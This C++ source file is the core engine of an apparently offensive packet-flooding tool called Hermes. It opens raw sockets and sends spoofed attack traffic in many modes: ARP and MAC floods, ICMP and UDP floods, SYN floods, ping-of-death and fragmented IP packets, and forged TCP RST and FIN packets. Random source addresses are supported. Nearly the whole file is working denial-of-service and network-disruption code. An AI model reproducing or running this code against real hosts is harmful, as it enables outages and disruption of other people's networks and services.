#include "engine.hpp"
#include <thread>
#include <vector>
#include <iostream>
#include <chrono>
#include <cstring>
#include <unistd.h>
#include <sys/socket.h>
#include <arpa/inet.h>
#include <net/if.h>
#include "../layer2/ethernet.hpp"
#include "../layer2/arp.hpp"
#include "../layer3/ip.hpp"
#include "../layer3/icmp.hpp"
#include "../layer4/tcp.hpp"
#include "../layer4/udp.hpp"
#include "../utils/checksum.hpp"
#include "../utils/random.hpp"

Engine::Engine(const Config& config) : m_config(config) {}
Engine::~Engine() {}

int Engine::createRawSocket() {
    int sockfd = -1;
    switch (m_config.layer) {
        case Layer::L2: {
#ifdef __linux__
            sockfd = socket(AF_PACKET, SOCK_RAW, htons(ETH_P_ALL));
#elif defined(__APPLE__)
            sockfd = socket(AF_INET, SOCK_DGRAM, 0);
#endif
            break;
        }
        case Layer::L3: {
            sockfd = socket(AF_INET, SOCK_RAW, IPPROTO_RAW);
            if (sockfd >= 0) {
                int on = 1;
                setsockopt(sockfd, IPPROTO_IP, IP_HDRINCL, &on, sizeof(on));
            }
            break;
        }
        case Layer::L4: {
            int proto = IPPROTO_RAW;
            if (m_config.mode == Mode::UDP_FLOOD) proto = IPPROTO_UDP;
            else proto = IPPROTO_TCP;
            sockfd = socket(AF_INET, SOCK_RAW, proto);
            if (sockfd >= 0) {
                int on = 1;
                setsockopt(sockfd, IPPROTO_IP, IP_HDRINCL, &on, sizeof(on));
            }
            break;
        }
    }
    if (sockfd < 0) {
        std::cerr << "[!] Failed to create raw socket. Are you root?\n";
    }
    return sockfd;
}

void Engine::applyDelay(uint64_t packetIndex) {
    if (m_config.rampMs > 0) {
        uint32_t delay = m_config.rampMs;
        for (uint64_t i = 0; i < packetIndex && delay > 1; i++) delay /= 2;
        std::this_thread::sleep_for(std::chrono::milliseconds(delay));
    } else if (m_config.spikeMs > 0) {
        uint32_t delay = HermesRandom::randomUint32(0, m_config.spikeMs);
        std::this_thread::sleep_for(std::chrono::milliseconds(delay));
    } else if (m_config.rateMs > 0) {
        std::this_thread::sleep_for(std::chrono::milliseconds(m_config.rateMs));
    }
}

void Engine::workerThread(uint32_t threadId) {
    int sockfd = createRawSocket();
    if (sockfd < 0) return;
    struct sockaddr_in destAddr;
    memset(&destAddr, 0, sizeof(destAddr));
    destAddr.sin_family = AF_INET;
    if (!m_config.targetIP.empty()) {
        inet_pton(AF_INET, m_config.targetIP.c_str(), &destAddr.sin_addr);
    }
    ThreadStats localStats;
    for (uint64_t i = 0; i < m_config.countPerThread; i++) {
        std::vector<uint8_t> packet;
        std::string srcIP = m_config.sourceIP;
        if (srcIP == "random") srcIP = HermesRandom::randomIPv4();
        else if (srcIP.empty()) srcIP = "10.0.0.1";
        uint16_t srcPort = m_config.sourcePort;
        if (srcPort == 0) srcPort = HermesRandom::randomPort();
        switch (m_config.mode) {
            case Mode::ARP_FLOOD:
                packet = ArpBuilder::buildRequest(
                    m_config.sourceMAC.empty() ? HermesRandom::randomMAC() : m_config.sourceMAC,
                    srcIP, m_config.targetIP.empty() ? "192.168.1.1" : m_config.targetIP);
                break;
            case Mode::MAC_FLOOD: {
                uint32_t sz = m_config.payloadSize > 0 ? m_config.payloadSize : 64;
                packet = EthernetBuilder::buildFrame(
                    HermesRandom::randomMAC(), m_config.targetMAC, 0x0800,
                    HermesRandom::randomPayload(sz));
                break;
            }
            case Mode::CUSTOM_FRAME: {
                uint32_t sz = m_config.payloadSize > 0 ? m_config.payloadSize : 64;
                packet = EthernetBuilder::buildFrame(
                    m_config.sourceMAC.empty() ? HermesRandom::randomMAC() : m_config.sourceMAC,
                    m_config.targetMAC, 0x0800, HermesRandom::randomPayload(sz));
                break;
            }
            case Mode::ICMP_FLOOD:
                packet = IcmpBuilder::buildEchoRequest(
                    srcIP, m_config.targetIP, i & 0xFFFF, i & 0xFFFF);
                break;
            case Mode::IP_FRAG: {
                uint32_t sz = m_config.payloadSize > 0 ? m_config.payloadSize : 2048;
                packet = IpBuilder::buildFragmented(srcIP, m_config.targetIP, sz);
                break;
            }
            case Mode::PING_OF_DEATH:
                packet = IcmpBuilder::buildOversized(srcIP, m_config.targetIP, 65535);
                break;
            case Mode::SYN_FLOOD:
                packet = TcpBuilder::buildSYN(srcIP, m_config.targetIP, srcPort, m_config.targetPort);
                break;
            case Mode::UDP_FLOOD: {
                uint32_t sz = m_config.payloadSize > 0 ? m_config.payloadSize : 64;
                packet = UdpBuilder::buildDatagram(srcIP, m_config.targetIP,
                    srcPort, m_config.targetPort, HermesRandom::randomPayload(sz));
                break;
            }
            case Mode::TCP_RST:
                packet = TcpBuilder::buildRST(srcIP, m_config.targetIP, srcPort, m_config.targetPort);
                break;
            case Mode::TCP_FIN:
                packet = TcpBuilder::buildFIN(srcIP, m_config.targetIP, srcPort, m_config.targetPort);
                break;
            default: break;
        }
        if (packet.empty()) continue;
        ssize_t sent = sendto(sockfd, packet.data(), packet.size(), 0,
            (struct sockaddr*)&destAddr, sizeof(destAddr));
        if (sent > 0) {
            localStats.packetsSent++;
            localStats.bytesSent += static_cast<uint64_t>(sent);
        } else {
            localStats.errors++;
        }
        if (m_config.verbose) {
            std::cout << "[T" << threadId << "] pkt=" << i
                      << " size=" << packet.size()
                      << " sent=" << sent << "\n";
        }
        applyDelay(i);
    }
    close(sockfd);
    m_stats.totalPackets.fetch_add(localStats.packetsSent);
    m_stats.totalBytes.fetch_add(localStats.bytesSent);
    m_stats.totalErrors.fetch_add(localStats.errors);
}

void Engine::printLiveStats() {
    std::cout << "\r[*] Packets: " << m_stats.totalPackets.load()
              << " | Bytes: " << m_stats.totalBytes.load()
              << " | Errors: " << m_stats.totalErrors.load()
              << "     " << std::flush;
}
